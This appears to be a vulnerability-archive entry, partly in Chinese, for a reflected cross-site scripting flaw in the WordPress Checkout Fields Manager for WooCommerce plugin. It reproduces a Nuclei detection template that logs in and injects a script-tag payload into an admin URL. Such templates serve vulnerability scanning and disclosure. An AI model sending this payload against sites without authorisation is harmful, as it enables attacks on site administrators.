---
title: 'checkout-fields-manager-xss: WordPress Checkout Fields Manager for WooCommerce <5.5.7 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Checkout Fields Manager for WooCommerce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/checkout-fields-manager-xss.yaml
biupoc_url: https://poc.biu.life/ti/HHHop04KcHfy5mq-du9X2aU2hzJdZ1cORdp-wR-6tv8Bg29AsvkETnbpvil_JNJf3GUyUNUKwGoxG3yFkF9PDS1LCvCDkoUT_8hIC6NGkGiCTQC7iliJpFSRzeQ8q9IOF7CclvBjxCfMr-Md2BkRAf6K
references:
- https://wpscan.com/vulnerability/ea617acd-348a-4060-a8bf-08ab3b569577/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-checkout-manager/checkout-fields-manager-for-woocommerce-556-reflected-cross-site-scripting
- https://wordpress.org/plugins/woocommerce-checkout-manager/
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://wpscan.com/plugin/woocommerce-checkout-manager/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-checkout-manager
---

# checkout-fields-manager-xss: WordPress Checkout Fields Manager for WooCommerce <5.5.7 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HHHop04KcHfy5mq-du9X2aU2hzJdZ1cORdp-wR-6tv8Bg29AsvkETnbpvil_JNJf3GUyUNUKwGoxG3yFkF9PDS1LCvCDkoUT_8hIC6NGkGiCTQC7iliJpFSRzeQ8q9IOF7CclvBjxCfMr-Md2BkRAf6K) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Checkout Fields Manager for WooCommerce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Checkout Fields Manager for WooCommerce 5.5.7 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: checkout-fields-manager-xss

info:
  name: WordPress Checkout Fields Manager for WooCommerce <5.5.7 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress Checkout Fields Manager for WooCommerce 5.5.7 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/ea617acd-348a-4060-a8bf-08ab3b569577
    - https://wordpress.org/plugins/woocommerce-checkout-manager
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: xss,wp,wordpress,authenticated,woocommerce,wpscan,wp-plugin,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=wc-settings&tab=wooccm&section=advanced&">--><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '>--><script>alert(1)</script>&action=wooccm_nuke_options&'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ec8ad1543ddff43a0993123b4e7f497203efbfbe560533c8ddf3cbbaedf93941022100e277e8b5501d14e637bf3e511708fac7e5dc8210bf807b5eedda0e254f63a832:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_checkout-fields-manager-xss-wordpress-checkout-fields-manager-for-woocommerce-5-5-7-cross.yaml`](../../pocs/2025/2025_checkout-fields-manager-xss-wordpress-checkout-fields-manager-for-woocommerce-5-5-7-cross.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/checkout-fields-manager-xss.yaml
- https://wpscan.com/vulnerability/ea617acd-348a-4060-a8bf-08ab3b569577/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-checkout-manager/checkout-fields-manager-for-woocommerce-556-reflected-cross-site-scripting
- https://wordpress.org/plugins/woocommerce-checkout-manager/
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://wpscan.com/plugin/woocommerce-checkout-manager/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-checkout-manager
